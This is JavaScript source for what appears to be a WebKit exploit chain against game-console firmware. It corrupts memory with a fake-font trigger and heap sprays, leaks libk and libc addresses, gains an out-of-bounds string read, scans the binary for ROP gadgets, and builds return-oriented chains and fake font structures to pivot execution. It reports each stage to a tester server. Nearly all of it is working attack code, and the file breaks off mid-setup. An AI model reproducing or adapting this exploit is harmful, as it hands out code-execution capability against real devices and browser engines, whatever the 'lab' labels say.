// Galberik Userland 2.0 (Andrew-dll, MIT) adapted for Kraken + Inkjet experimental chain.
// Experimental firmware calibration build: sends beacons/logs to the host/Tester server.
//#region FinalRound
async function gcPressure(small) {
  // Allocate small batches with event-loop yields and stop as soon as the
  // FinalizationRegistry sentinel is collected. This gets a real GC without
  // leaving a 25MB pressure block resident for the next round to trip over.
  let collected = false;
  let registry = null;
  if (typeof FinalizationRegistry === 'function') {
    try {
      registry = new FinalizationRegistry(() => { collected = true; });
      (function () {
        const token = { krakenGcToken: 1 };
        registry.register(token, 0);
      })();
    } catch (e) { registry = null; }
  }
  const maxArrays = 128;
  const batchSize = 1;
  let i = 0;
  while (i < maxArrays) {
    const n = Math.min(batchSize, maxArrays - i);
    for (let k = 0; k < n; k += 1) new Array(32768).fill(13.37);
    i += n;
    await Promise.resolve();
    if (collected) break;
  }
  if (typeof globalThis.gc === 'function') {
    try {
      globalThis.gc();
    } catch {}
  }
}

function stageFinalSpray(config) {
  const bytes = buildFinalChunkBytes(config.moduleBase, config.chunk, config.requestAddr);
  const out = [];
  for (let i = 0; i < config.finalSpray; i += 1) out.push(bytesToFlatString(bytes));
  return out;
}

function runFinalRound(config, family) {
  const LAYOUT = activeLayout();
  if (!state.leak || state.leak.chunk === null || state.leak.chunk === undefined) fail('Leak chunk is not available');
  const nKeys = config.keysInGetter;
  const sprayN = config.finalSpray;
  const chunkBase = BigInt(state.leak.chunk);
  const bytes = finalTableBytes(chunkBase);
  if (!family) fail('Final round family is missing');
  const spray = [];
  const face = addFamily(family, null);
  let triggered = false;

  installThenGetter(() => {
    if (triggered) return;
    triggered = true;
    for (let k = 0; k < nKeys; k += 1) {
      try {
        measure(family + ', sans-serif', 30 + k);
      } catch {}
    }
    for (let k = 0; k < sprayN; k += 1) {
      try {
        spray.push(bytesToFlatString(bytes));
      } catch {}
    }
  });

  try {
    measure(family, 10, String.fromCharCode(LAYOUT.triggerChar));
  } finally {
    restoreThenGetter();
  }

  const target = BigInt(chunkBase) + BigInt(LAYOUT.dataDelta) + BigInt(LAYOUT.objects.ranges);
  let hit = null;
  for (let i = 0; i < spray.length; i += 1) {
    for (let b = 0; b < LAYOUT.bucketCount; b += 1) {
      const st = bucketState(spray[i], b);
      if (st.size === 2 && st.cap === 2 && st.buffer === target) {
        hit = st;
        break;
      }
    }
    if (hit) break;
  }
  let diag = null;
  if (!hit) {
    const changed = [];
    for (let i = 0; i < spray.length; i += 1) {
      for (let b = 0; b < LAYOUT.bucketCount; b += 1) {
        const st = bucketState(spray[i], b);
        if (st.size !== 1 || st.cap !== 2 || st.buffer !== target) {
          changed.push([i, b, st.size, st.cap, st.buffer.toString(16)]);
        }
      }
    }
    diag = { target: target.toString(16), changed: changed.slice(0, 16), changedCount: changed.length };
  }
  return { ok: !!hit, family, diag, spray, face };
}
//#endregion
//#region Direct custom-chain rounds
function labSleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function readU64FromItem(item, off) {
  let v = 0n;
  for (let j = 7; j >= 0; j -= 1) v = (v << 8n) | BigInt(item.charCodeAt(off + j) & 0xff);
  return v;
}

function cleanTail(U, O, m) {
  return [
    m + BigInt(O.wk_pop_r14_ret), U + 4n,
    m + BigInt(O.wk_pop_rcx_ret), m + BigInt(O.wk_leave_ret),
    m + BigInt(O.wk_pop_rax_ret), 100n, m + BigInt(O.jmp_rcx),
  ];
}

async function freshRound(s, bytes, label, headerCount) {
  const L = activeLayout();
  try { if (s.face && document.fonts && typeof document.fonts.delete === 'function') document.fonts.delete(s.face); } catch (e) {}
  s.face = null;
  s.spray = null;
  s.tableSpray = null;
  globalThis.__labState = null;
  await gcPressure(true);
  const spray2 = [];
  for (let i = 0; i < s.runtime.finalSpray; i += 1) spray2.push(bytesToFlatString(bytes));
  const family2 = 'galberik_2_0_fake_font_' + label;
  logger.info(`[LAB] ${label} trigger start qwords=${headerCount}`);
  const res = runFinalRound(s.runtime, family2);
  s.spray = spray2;
  s.tableSpray = res.spray || [];
  s.family = family2;
  s.face = res.face;
  return { spray2, res, family2 };
}
async function customRound(s, qwords, label) {
  const L = activeLayout();
  if (qwords.length > 40) throw new Error('chain too long: ' + qwords.length);
  const bytes = buildFinalChunkBytes(s.runtime.moduleBase, s.runtime.chunk, s.runtime.requestAddr, 'unused');
  for (let i = 0; i < qwords.length; i += 1) writeU64(bytes, L.objects.sf + 8 * i, qwords[i]);
  const { spray2, res } = await freshRound(s, bytes, label, qwords.length);
  let hit = -1;
  let v1 = 0n;
  let v2 = 0n;
  for (let i = 0; i < spray2.length; i += 1) {
    const x = readU64FromItem(spray2[i], L.objects.r1);
    if (x !== 0n) {
      hit = i;
      v1 = x;
      v2 = readU64FromItem(spray2[i], L.objects.r2);
      break;
    }
  }
  logger.info(`[LAB] ${label} done ok=${res.ok ? 1 : 0} hit=${hit} v1=${toHex(v1)} v2=${toHex(v2)}`);
  await labSleep(80);
  return { ok: !!(res && res.ok), v1, v2, hit };
}

async function retargetRound(s, basePtr, label) {
  const L = activeLayout();
  const O = activeOffsets();
  const m = BigInt(s.runtime.moduleBase);
  const chunkBig = BigInt(s.runtime.chunk);
  const U = chunkBig + BigInt(L.dataDelta);
  const G = (r) => m + BigInt(r);
  const q = [];
  const P = (x) => q.push(BigInt.asUintN(64, BigInt(x)));
  // q1 must stay 0 (cairo_scaled_font_t.status at SF+8).
  P(G(O.wk_pop_rax_ret)); P(0n);
  // Rewrite hit StringImpl header: low32=2, high32=0x10ffff length.
  P(G(O.wk_pop_rax_ret)); P(0x0100000000000002n);
  P(G(O.wk_pop_rdi_ret)); P(chunkBig);
  P(G(O.wk_store_rax_ret));
  // Rewrite m_data to basePtr.
  P(G(O.wk_pop_rax_ret)); P(BigInt(basePtr));
  P(G(O.wk_pop_rdi_ret)); P(chunkBig + 8n);
  P(G(O.wk_store_rax_ret));
  for (const w of cleanTail(U, O, m)) q.push(w);
  const bytes = buildFinalChunkBytes(s.runtime.moduleBase, s.runtime.chunk, s.runtime.requestAddr, 'unused');
  for (let i = 0; i < q.length; i += 1) writeU64(bytes, L.objects.sf + 8 * i, q[i]);
  const { spray2, res } = await freshRound(s, bytes, label, q.length);
  logger.info(`[LAB] ${label} fresh returned ok=${res.ok ? 1 : 0} tables=${res.spray ? res.spray.length : 0}`);
  let hit = -1;
  let hitLen = -1;
  let hitC0 = -1;
  for (let i = 0; i < spray2.length; i += 1) {
    let len = -1;
    let c0 = 0;
    try { len = spray2[i].length; } catch (e) {}
    try { c0 = spray2[i].charCodeAt(0) & 0xff; } catch (e) {}
    if (len !== L.chars || c0 !== 0) {
      hit = i;
      hitLen = len;
      hitC0 = c0;
      break;
    }
  }
  if (hit >= 0) s.oobStr = spray2[hit];
  logger.info(`[LAB] ${label} done ok=${res.ok ? 1 : 0} hit=${hit} len=${hitLen} c0=${hitC0} base=${toHex(basePtr)}`);
  await labSleep(80);
  return { hit, len: hitLen, c0: hitC0 };
}

function oobStrByte(str, off) {
  return str.charCodeAt(off) & 0xff;
}

function oobStrU64(str, off) {
  let x = 0n;
  for (let i = 7; i >= 0; i -= 1) x = (x << 8n) | BigInt(oobStrByte(str, off + i));
  return x;
}

function probeQ() { return typeof globalThis.__krakenProbeState === 'function' ? globalThis.__krakenProbeState() : null; }

async function runDirectActions(s) {
  const L = activeLayout();
  const O = activeOffsets();
  const m = BigInt(s.runtime.moduleBase);
  const U = BigInt(s.runtime.chunk) + BigInt(L.dataDelta);
  const G = (r) => m + BigInt(r);
  const expBeacon = (tag, data) => { try { const raw = globalThis.__krakenBeaconSync; if (typeof raw === 'function') raw(tag, String(data)); } catch (ignore_exp) {} };
  const setStage = (stage, detail) => { try { if (typeof globalThis.__krakenSetStage === 'function') globalThis.__krakenSetStage(stage, detail || ''); } catch (ignore_stage) {} };
  const buildId = (typeof globalThis.__krakenBuild === 'string') ? globalThis.__krakenBuild : 'unknown';
  const markStage = (stage, detail) => { setStage(stage, detail); };
  const profile = activeProfile();
  const legacyGadgetFallback = { wk_pop_r8_ret: 0x8ce1c, wk_pop_r9_ret: 0x80536, wk_pop_rsp_ret: 0xa1488 };
  const initialGadget = (key) => {
    const v = O[key];
    if (typeof v === 'number' && v > 0) return { rva: v, source: 'profile' };
    if (profile.discoverGadgets) return { rva: null, source: 'pending' };
    return { rva: legacyGadgetFallback[key], source: 'legacy-fallback' };
  };
  const gadgetInfo = {
    wk_pop_r8_ret: initialGadget('wk_pop_r8_ret'),
    wk_pop_r9_ret: initialGadget('wk_pop_r9_ret'),
    wk_pop_rsp_ret: initialGadget('wk_pop_rsp_ret'),
  };
  const origPid = s.hitIndex >= 0 ? readU64FromItem(s.spray[s.hitIndex], L.objects.r1) : 0n;
  logger.info(`[LAB] start hitIndex=${s.hitIndex} origPid=${toHex(origPid)} oobBase=${toHex(s.runtime.oobBase)}`);
  // Round 1: discover libk/libc. Prefer the profile's strerror GOT slot and
  // fall back to the historical 14.00/14.10 slot if the profile value is not
  // valid on this firmware.
  markStage('discover', 'start');
  const strerrorGotPrimary = (typeof O.wk_strerror_got === 'number' && O.wk_strerror_got > 0) ? O.wk_strerror_got : 0x3352260;
  const buildDiscoverChain = (strerrorGot) => {
    const q = [];
    const PA = (x) => q.push(BigInt.asUintN(64, BigInt(x)));
    PA(G(O.wk_pop_rax_ret)); PA(0n);
    PA(G(O.wk_pop_rdi_ret)); PA(G(O.wk_errno_got)); PA(G(O.wk_load_rax_rdi_ret));
    PA(G(O.wk_pop_rdi_ret)); PA(U + BigInt(L.objects.r1)); PA(G(O.wk_store_rax_ret));
    PA(G(O.wk_pop_rdi_ret)); PA(G(strerrorGot)); PA(G(O.wk_load_rax_rdi_ret));
    PA(G(O.wk_pop_rdi_ret)); PA(U + BigInt(L.objects.r2)); PA(G(O.wk_store_rax_ret));
    for (const w of cleanTail(U, O, m)) q.push(w);
    return q;
  };
  let strerrorGotUsed = strerrorGotPrimary;
  let ra = await customRound(s, buildDiscoverChain(strerrorGotUsed), 'discover');
  if (ra.v1 === 0n || ra.v2 <= 0x7b5a0n) {
    const altGot = 0x3352260;
    if (altGot !== strerrorGotPrimary) {
      logger.info(`[LAB] discover retry with legacy strerror GOT 0x${altGot.toString(16)}`);
      const raAlt = await customRound(s, buildDiscoverChain(altGot), 'discover_alt');
      if (raAlt.v1 !== 0n && raAlt.v2 > 0x7b5a0n) { ra = raAlt; strerrorGotUsed = altGot; }
    }
  }
  logger.info(`[LAB] discover anchor=${toHex(ra.v1)} strerror=${toHex(ra.v2)} hit=${ra.hit} got=0x${strerrorGotUsed.toString(16)}`);
  expBeacon('EXP_DISCOVER', `anchor=0x${ra.v1.toString(16)}|strerror=0x${ra.v2.toString(16)}|errno_got=0x${Number(O.wk_errno_got).toString(16)}|strerror_got=0x${Number(strerrorGotUsed).toString(16)}|strerror_got_profile=0x${Number(strerrorGotPrimary).toString(16)}|hit=${ra.hit}|build=${buildId}`);
  if (ra.v1 === 0n) { expBeacon('EXP_FAIL', 'stage=discover|libk_anchor=0'); return { ok: false, verdict: 'galberik: discover failed', experimental: true, engine: 'galberik' }; }
  const libk = BigInt.asUintN(64, ra.v1 - BigInt(O.lk_errno));
  const libc = BigInt.asUintN(64, ra.v2 - 0x7b5a0n);
  const syswrap = libk + 0x1c507n;
  const memcpyFn = libc + 0x3e80n;
  const memsetFn = libc + 0x14850n;
  logger.info(`[LAB] libk=${toHex(libk)} libc=${toHex(libc)} syswrap=${toHex(syswrap)} memcpy=${toHex(memcpyFn)}`);
  expBeacon('EXP_DISCOVER', `stage=resolved|libk=0x${libk.toString(16)}|libc=0x${libc.toString(16)}|syswrap=0x${syswrap.toString(16)}|memcpy=0x${memcpyFn.toString(16)}|build=${buildId}`);

  // Round 2: retarget hit StringImpl to ptr_A and scan up to 8MB for 4KB marker.
  const ptrA = BigInt(s.runtime.oobBase);
  const rr = await retargetRound(s, ptrA, 'retarget');
  if (rr.hit < 0) { expBeacon('EXP_FAIL', 'stage=retarget|hit=-1'); return { ok: false, verdict: 'galberik: retarget failed', experimental: true, engine: 'galberik' }; }
  const markerMap = globalThis.__labBuffers.markerMap;
  let stageBase = 0n;
  let stageBuf = null;
  let segBufs = [];
  {
    const oobStr = s.oobStr;
    const SCAN_LIMIT = 0x1000000;
    const found = [];
    let verifiedSmall = 0;
    let lastSmallAddr = null;
    let curRun = 0;
    let maxRun = 0;
    let off = 0;
    let lastLog = 0;
    // Fast, allocation-light marker scan. Avoids creating BigInt objects per
    // 8-byte window (which caused significant GC pressure/OOM on the full
    // Inkjet page). Marker values have fixed high 32 bits:
    //   small 0x534d414c + idx(0..127), big1 0x42494731 + idx(0..3), big2 0x42494732 + idx(0..1)
    while (off < SCAN_LIMIT) {
      if (off - lastLog >= 0x100000) { lastLog = off; logger.info(`[LAB] scan off=0x${off.toString(16)} found=${found.length} verifiedSmall=${verifiedSmall} maxRun=${maxRun}`); }
      const h0 = oobStr.charCodeAt(off + 4) & 0xff, h1 = oobStr.charCodeAt(off + 5) & 0xff, h2 = oobStr.charCodeAt(off + 6) & 0xff, h3 = oobStr.charCodeAt(off + 7) & 0xff;
      const hi = (h0 | (h1 << 8) | (h2 << 16) | (h3 << 24)) >>> 0;
      let limit = 0, base = 0;
      if (hi === 0x534d414c) { limit = 256; base = 0x534d414c00000000n; }
      else if (hi === 0x42494731) { limit = 4; base = 0x4249473100000000n; }
      else if (hi === 0x42494732) { limit = 2; base = 0x4249473200000000n; }
      if (limit) {
        const l0 = oobStr.charCodeAt(off) & 0xff, l1 = oobStr.charCodeAt(off + 1) & 0xff, l2 = oobStr.charCodeAt(off + 2) & 0xff, l3 = oobStr.charCodeAt(off + 3) & 0xff;
        const lo = (l0 | (l1 << 8) | (l2 << 16) | (l3 << 24)) >>> 0;
        if (lo < limit) {
          const meta = markerMap.get(base + BigInt(lo));
          if (meta) {
            const addr = ptrA + BigInt(off);
            const dv = new DataView(meta.buf.buffer, meta.buf.byteOffset, meta.buf.byteLength);
            const orig = dv.getBigUint64(0, true);
            dv.setBigUint64(0, 0x1122334455667788n, true);
            const v0 = oobStr.charCodeAt(off) & 0xff, v1 = oobStr.charCodeAt(off + 1) & 0xff, v2 = oobStr.charCodeAt(off + 2) & 0xff, v3 = oobStr.charCodeAt(off + 3) & 0xff;
            const v4 = oobStr.charCodeAt(off + 4) & 0xff, v5 = oobStr.charCodeAt(off + 5) & 0xff, v6 = oobStr.charCodeAt(off + 6) & 0xff, v7 = oobStr.charCodeAt(off + 7) & 0xff;
            dv.setBigUint64(0, orig, true);
            const verified = v0 === 0x88 && v1 === 0x77 && v2 === 0x66 && v3 === 0x55 && v4 === 0x44 && v5 === 0x33 && v6 === 0x22 && v7 === 0x11;
            found.push({ kind: meta.kind, idx: meta.idx, off, addr, buf: meta.buf, size: meta.buf.length, verified });
            if (verified && meta.buf.length === 0x1000) {
              verifiedSmall += 1;
              if (lastSmallAddr !== null && addr === lastSmallAddr + 0x1000n) curRun += 1;
              else curRun = 1;
              lastSmallAddr = addr;
              if (curRun > maxRun) maxRun = curRun;
            }
          }
        }
      }
      off += 8;
      // Stop once a solid contiguous stage run is found. The Kraken adapter
      // needs at least 42 contiguous 4KB pages (stage arena + ROP stack); the
      // smallest verified lab run was 48 pages. Stopping at 48 avoids scanning
      // past the marker arena, which crashes the full Inkjet page past 5 MB.
      if (verifiedSmall >= 256 || maxRun >= 48) break;
    }
    if (maxRun > 0) logger.info(`[LAB] scan stop off=0x${off.toString(16)} verifiedSmall=${verifiedSmall} maxRun=${maxRun}`);
    const bigs = found.filter((x) => x.size >= 0x10000);
    const vs = found.filter((x) => x.verified && x.size === 4096);
    vs.sort((a, b) => (a.addr < b.addr ? -1 : a.addr > b.addr ? 1 : 0));
    const runs = [];
    let cur = null;
    for (const x of vs) {
      if (cur && x.addr === cur.last + 0x1000n) { cur.count += 1; cur.last = x.addr; cur.bufs.push(x.buf); }
      else { cur = { start: x.addr, last: x.addr, count: 1, bufs: [x.buf] }; runs.push(cur); }
    }
    runs.sort((a, b) => b.count - a.count);
    const topRuns = runs.slice(0, 6).map((r) => `0x${r.start.toString(16)}:${r.count}`).join(';');
    logger.info(`[LAB] scan done found=${found.length} verifiedSmall=${vs.length} bigs=${bigs.length} runs=${JSON.stringify(runs.slice(0, 6).map((r) => ({ start: toHex(r.start), count: r.count, size: r.count * 4096 })))}`);
    expBeacon('EXP_SCAN', `found=${found.length}|verifiedSmall=${vs.length}|bigs=${bigs.length}|runs=${runs.length}|top=${topRuns}`);
    markStage('scan', `found=${found.length}|verifiedSmall=${vs.length}|runs=${runs.length}|top=${topRuns.slice(0, 180)}`);
    if (runs.length) {
      const pick = runs[0];
      stageBase = pick.start;
      stageBuf = pick.bufs[0];
      segBufs = pick.bufs.slice();
      logger.info(`[LAB] stage pick composite addr=${toHex(stageBase)} count=${pick.count} size=${pick.count * 4096} verify=1`);
    }
  }
  if (!stageBuf) { logger.error('[LAB] no stage buffer found'); expBeacon('EXP_FAIL', 'stage=scan|no_stage_buffer'); return { ok: false, verdict: 'galberik: no stage buffer', experimental: true, engine: 'galberik' }; }
  s.oobStr = null;
  // Drop the 200+ unused marker buffers/map now that the 48-page stage has
  // been selected; otherwise they stay live through the init fresh round.
  globalThis.__labBuffers = null;

  const segViews = segBufs.map((b) => new DataView(b.buffer, b.byteOffset, b.byteLength));
  const stageSize = segBufs.length * 0x1000;
  const isP1410 = (typeof probeUsesP1410Layout === 'function')
    ? probeUsesP1410Layout(globalThis.POC_SCRIPT)
    : globalThis.POC_SCRIPT === 'payload.probe1410.js';
  const minStage = isP1410 ? 0x18000 : 0x23000;
  if (stageSize < minStage) {
    const msg = `stage too small (${segBufs.length} pages)`;
    logger.error('[LAB] ' + msg);
    expBeacon('EXP_FAIL', 'stage=scan|' + msg);
    return { ok: false, verdict: 'galberik: ' + msg, experimental: true, engine: 'galberik' };
  }
  // Keep the ROP chain above the probe heap but leave 32KB of stage tail for
  // large probe rounds (P1410 R2/raw-write chains need the full 0x8000 tail).
  const CHAIN_OFF = Math.max(stageSize - 0x8000, isP1410 ? 0x10000 : 0x21100);
  logger.info(`[LAB] composite stage base=${toHex(stageBase)} segments=${segBufs.length} size=${stageSize} chainOff=0x${CHAIN_OFF.toString(16)}`);
  expBeacon('EXP_STAGE', `base=0x${stageBase.toString(16)}|segments=${segBufs.length}|size=${stageSize}|chainOff=0x${CHAIN_OFF.toString(16)}`);
  markStage('stage', `base=0x${stageBase.toString(16)}|segments=${segBufs.length}|size=${stageSize}|chainOff=0x${CHAIN_OFF.toString(16)}`);

  // 14.40/14.42 profiles do not yet have measured r8/r9/rsp gadgets. Resolve
  // them on-console from WebKit text using the already-proven retarget round;
  // this is tester-only calibration code and leaves the shared probes untouched.
  if (gadgetInfo.wk_pop_r8_ret.rva === null || gadgetInfo.wk_pop_r9_ret.rva === null || gadgetInfo.wk_pop_rsp_ret.rva === null) {
    markStage('gadgets', 'scan');
    const tG0 = Date.now();
    const foundG = { wk_pop_r8_ret: null, wk_pop_r9_ret: null, wk_pop_rsp_ret: null };
    let elfMagic = 0;
    let execRanges = [];
    let scanChunks = [];
    try {
      const first = await retargetRound(s, m, 'gadscan0');
      if (first.hit < 0 || !s.oobStr) throw new Error('gadget scan retarget failed');
      const hdr = s.oobStr;
      const rb = (off) => hdr.charCodeAt(off) & 0xff;
      elfMagic = (rb(0) | (rb(1) << 8) | (rb(2) << 16) | (rb(3) << 24)) >>> 0;
      if (elfMagic === 0x464c457f) {
        try {
          const u16 = (off) => (rb(off) | (rb(off + 1) << 8)) >>> 0;
          const u32 = (off) => (rb(off) | (rb(off + 1) << 8) | (rb(off + 2) << 16) | (rb(off + 3) << 24)) >>> 0;
          const u64 = (off) => BigInt(u32(off)) | (BigInt(u32(off + 4)) << 32n);
          const phoff = u64(0x20);
          const phentsize = u16(0x36);
          const phnum = u16(0x38);
          if (phoff < 0x1000000n && phentsize >= 0x38 && phnum > 0) {
            for (let i = 0; i < phnum && i < 64; i += 1) {
              const p = Number(phoff) + i * phentsize;
              if (p + 0x28 > hdr.length) break;
              const type = u32(p);
              const flags = u32(p + 4);
              const vaddr = u64(p + 0x10);
              const filesz = u64(p + 0x20);
              if (type === 1 && (flags & 1) !== 0 && filesz > 0n && filesz < 0x8000000n && vaddr < 0x8000000n) {
                execRanges.push([Number(vaddr), Number(vaddr + filesz)]);
              }
            }
          }
        } catch (ignorePh) { execRanges = []; }
      }
      if (execRanges.length === 0) execRanges = [[0x1000, 0x3000000]];
      const chunks = [];
      for (const [a, b] of execRanges) {
        let s0 = Math.floor(a / 0x1000000) * 0x1000000;
        while (s0 < b) { chunks.push(s0); s0 += 0x1000000; }
      }
      scanChunks = Array.from(new Set(chunks)).sort((a, b) => a - b).slice(0, 8);
      if (scanChunks.length === 0) scanChunks = [0, 0x1000000, 0x2000000];
      for (const chunkBase of scanChunks) {
        if (Object.keys(foundG).every((k) => foundG[k] !== null)) break;
        let str = (chunkBase === 0) ? hdr : null;
        if (!str) {
          const rr2 = await retargetRound(s, m + BigInt(chunkBase), 'gadscan' + (chunkBase >>> 24));
          if (rr2.hit < 0 || !s.oobStr) throw new Error('gadget scan retarget failed at 0x' + chunkBase.toString(16));
          str = s.oobStr;
        }
        const chunkEnd = chunkBase + 0x1000000;
        for (const [raStart, raEnd] of execRanges) {
          const a = Math.max(raStart, chunkBase);
          const b = Math.min(raEnd, chunkEnd);
          if (b <= a) continue;
          const start = a - chunkBase;
          const end = Math.min(b - chunkBase, str.length - 2);
          for (let i = start; i < end; i += 1) {
            const c0 = str.charCodeAt(i) & 0xff;
            if (c0 === 0x41 && foundG.wk_pop_r8_ret === null && foundG.wk_pop_r9_ret === null) {
              const c1 = str.charCodeAt(i + 1) & 0xff, c2 = str.charCodeAt(i + 2) & 0xff;
              if (c2 === 0xc3) {
                if (c1 === 0x58) foundG.wk_pop_r8_ret = chunkBase + i;
                else if (c1 === 0x59) foundG.wk_pop_r9_ret = chunkBase + i;
              }
            } else if (c0 === 0x41 && foundG.wk_pop_r8_ret === null) {
              if ((str.charCodeAt(i + 1) & 0xff) === 0x58 && (str.charCodeAt(i + 2) & 0xff) === 0xc3) foundG.wk_pop_r8_ret = chunkBase + i;
            } else if (c0 === 0x41 && foundG.wk_pop_r9_ret === null) {
              if ((str.charCodeAt(i + 1) & 0xff) === 0x59 && (str.charCodeAt(i + 2) & 0xff) === 0xc3) foundG.wk_pop_r9_ret = chunkBase + i;
            } else if (c0 === 0x5c && foundG.wk_pop_rsp_ret === null) {
              if ((str.charCodeAt(i + 1) & 0xff) === 0xc3) foundG.wk_pop_rsp_ret = chunkBase + i;
            }
            if (foundG.wk_pop_r8_ret !== null && foundG.wk_pop_r9_ret !== null && foundG.wk_pop_rsp_ret !== null) break;
          }
        }
      }
      logger.info(`[LAB] gadgets elf=0x${elfMagic.toString(16)} chunks=${scanChunks.map((x) => '0x' + x.toString(16)).join(',')} r8=${foundG.wk_pop_r8_ret === null ? '-' : '0x' + foundG.wk_pop_r8_ret.toString(16)} r9=${foundG.wk_pop_r9_ret === null ? '-' : '0x' + foundG.wk_pop_r9_ret.toString(16)} rsp=${foundG.wk_pop_rsp_ret === null ? '-' : '0x' + foundG.wk_pop_rsp_ret.toString(16)}`);
      for (const key of Object.keys(foundG)) {
        if (foundG[key] !== null) gadgetInfo[key] = { rva: foundG[key], source: 'scanned' };
      }
      const missingAfter = Object.keys(foundG).filter((k) => foundG[k] === null);
      expBeacon('EXP_GADGETS', `ok=${missingAfter.length === 0 ? 1 : 0}|r8=0x${(foundG.wk_pop_r8_ret === null ? 0 : foundG.wk_pop_r8_ret).toString(16)}|r9=0x${(foundG.wk_pop_r9_ret === null ? 0 : foundG.wk_pop_r9_ret).toString(16)}|rsp=0x${(foundG.wk_pop_rsp_ret === null ? 0 : foundG.wk_pop_rsp_ret).toString(16)}|missing=${missingAfter.join(',')}|chunks=${scanChunks.map((x) => '0x' + x.toString(16)).join(',')}|elf=0x${elfMagic.toString(16)}|ms=${Date.now() - tG0}|build=${buildId}`);
      if (missingAfter.length > 0) {
        const msg = 'gadget scan missed ' + missingAfter.join(',');
        markStage('gadgets', msg);
        return { ok: false, verdict: 'galberik: ' + msg, experimental: true, engine: 'galberik' };
      }
      markStage('gadgets', `r8=0x${foundG.wk_pop_r8_ret.toString(16)}|r9=0x${foundG.wk_pop_r9_ret.toString(16)}|rsp=0x${foundG.wk_pop_rsp_ret.toString(16)}`);
    } catch (e) {
      const msg = String(e && (e.stack || e.message) || e).slice(0, 400);
      logger.info('[LAB] gadget scan error ' + msg);
      expBeacon('EXP_GADGETS', `ok=0|missing=all|err=${msg}|chunks=${scanChunks.map((x) => '0x' + x.toString(16)).join(',')}|elf=0x${elfMagic.toString(16)}|ms=${Date.now() - tG0}|build=${buildId}`);
      expBeacon('EXP_FAIL', `stage=gadgets|msg=${msg}`);
      return { ok: false, verdict: 'galberik: gadget scan failed: ' + msg.slice(0, 120), experimental: true, engine: 'galberik' };
    }
  } else {
    expBeacon('EXP_GADGETS', `ok=1|source=profile|r8=0x${gadgetInfo.wk_pop_r8_ret.rva.toString(16)}|r9=0x${gadgetInfo.wk_pop_r9_ret.rva.toString(16)}|rsp=0x${gadgetInfo.wk_pop_rsp_ret.rva.toString(16)}|build=${buildId}`);
  }
  s.oobStr = null;
  const stageSetU8 = (off, val) => {
    if (off < 0 || off >= stageSize) throw new Error('stage off OOB ' + off);
    segViews[off >>> 12].setUint8(off & 0xfff, val & 0xff);
  };
  const stageGetU8 = (off) => {
    if (off < 0 || off >= stageSize) throw new Error('stage off OOB ' + off);
    return segViews[off >>> 12].getUint8(off & 0xfff);
  };
  const stageSetU64 = (off, val) => {
    let x = BigInt.asUintN(64, BigInt(val));
    for (let i = 0; i < 8; i += 1) { stageSetU8(off + i, Number(x & 0xffn)); x >>= 8n; }
  };
  const stageGetU64 = (off) => {
    let x = 0n;
    for (let i = 7; i >= 0; i -= 1) x = (x << 8n) | BigInt(stageGetU8(off + i));
    return x;
  };
  const stageSetBytes = (off, arr) => { for (let i = 0; i < arr.length; i += 1) stageSetU8(off + i, arr[i]); };
  const stageGetBytes = (off, len) => { const out = []; for (let i = 0; i < len; i += 1) out.push(stageGetU8(off + i)); return out; };

  const SF_OFF = 0x800;
  const F_OFF = 0xa00;
  const P_OFF = 0xb80;
  const ACC_OFF = 0xc00;
  const BK_OFF = 0xc20;
  const HT_OFF = 0xc40;
  const ENTRY_OFF = 0xcf0;
  const T_OFF = 0xd40;
  const RESULT_OFF = 0x0e00;
  const sfAddr = stageBase + BigInt(SF_OFF);
  const fAddr = stageBase + BigInt(F_OFF);
  const pAddr = stageBase + BigInt(P_OFF);
  const accAddr = stageBase + BigInt(ACC_OFF);
  const bkAddr = stageBase + BigInt(BK_OFF);
  const htAddr = stageBase + BigInt(HT_OFF);
  const entryAddr = stageBase + BigInt(ENTRY_OFF);
  const tAddr = stageBase + BigInt(T_OFF);
  const POP_R8_RVA = gadgetInfo.wk_pop_r8_ret.rva;
  const POP_R9_RVA = gadgetInfo.wk_pop_r9_ret.rva;
  const POP_RSP_RVA = gadgetInfo.wk_pop_rsp_ret.rva;
  const POP_R8 = G(POP_R8_RVA);
  const POP_R9 = G(POP_R9_RVA);
  const cleanTailR = (r14v) => [
    G(O.wk_pop_r14_ret), r14v,
    G(O.wk_pop_rcx_ret), G(O.wk_leave_ret),
    G(O.wk_pop_rax_ret), 100n, G(O.jmp_rcx),
  ];
  const emitCall = (chain, call) => {
    const args = call.args || [];
    chain.push(G(O.wk_pop_rax_ret), BigInt.asUintN(64, BigInt(call.rax || 0)));
    chain.push(G(O.wk_pop_rdi_ret), BigInt.asUintN(64, BigInt(args[0] || 0)));
    chain.push(G(O.wk_pop_rsi_ret), BigInt.asUintN(64, BigInt(args[1] || 0)));
    chain.push(G(O.wk_pop_rdx_ret), BigInt.asUintN(64, BigInt(args[2] || 0)));
    chain.push(G(O.wk_pop_rcx_ret), BigInt.asUintN(64, BigInt(args[3] || 0)));
    chain.push(POP_R8, BigInt.asUintN(64, BigInt(args[4] || 0)));
    chain.push(POP_R9, BigInt.asUintN(64, BigInt(args[5] || 0)));
    chain.push(BigInt.asUintN(64, BigInt(call.address)));
    if (call.storeOff !== undefined) {
      chain.push(G(O.wk_pop_rdi_ret), stageBase + BigInt(call.storeOff), G(O.wk_store_rax_ret));
    }
  };

  // Full stage graph template covering stage offsets 0x800..0xDFF.
  const g = new Uint8Array(0x600);
  const gw64 = (off, v) => writeU64(g, off - 0x800, v);
  const gw32 = (off, v) => writeU32(g, off - 0x800, v);
  const gw16 = (off, v) => writeU16(g, off - 0x800, v);
  const gw8 = (off, v) => writeU8(g, off - 0x800, v);
  // scaled font struct / bootstrap
  gw64(SF_OFF + 0x00, G(O.wk_pop_rax_ret));
  gw64(SF_OFF + 0x08, 0n);
  gw64(SF_OFF + 0x10, G(POP_RSP_RVA));
  gw64(SF_OFF + 0x18, stageBase + BigInt(CHAIN_OFF));
  gw64(SF_OFF + 0x190, 0n);
  gw64(SF_OFF + 0x198, htAddr);
  gw64(SF_OFF + 0x1a0, 0n);
  gw32(SF_OFF + 0x1b0, 0);
  gw32(SF_OFF + 0x1b4, 0);
  gw64(SF_OFF + 0x1e0, bkAddr);
  // fake Font
  gw64(F_OFF + 0x50, sfAddr);
  gw32(F_OFF + 0x60, 0x41200000);
  gw8(F_OFF + 0x64, 0);
  gw64(F_OFF + 0x78, tAddr);
  gw8(F_OFF + 0x80, 0);
  gw8(F_OFF + 0xf8, 0);
  gw16(F_OFF + 0x11a, 0);
  // fake GlyphPage
  gw32(P_OFF + 0x00, 0x100);
  gw64(P_OFF + 0x08, fAddr);
  gw16(P_OFF + 0x10, LAYOUT.glyphValue);
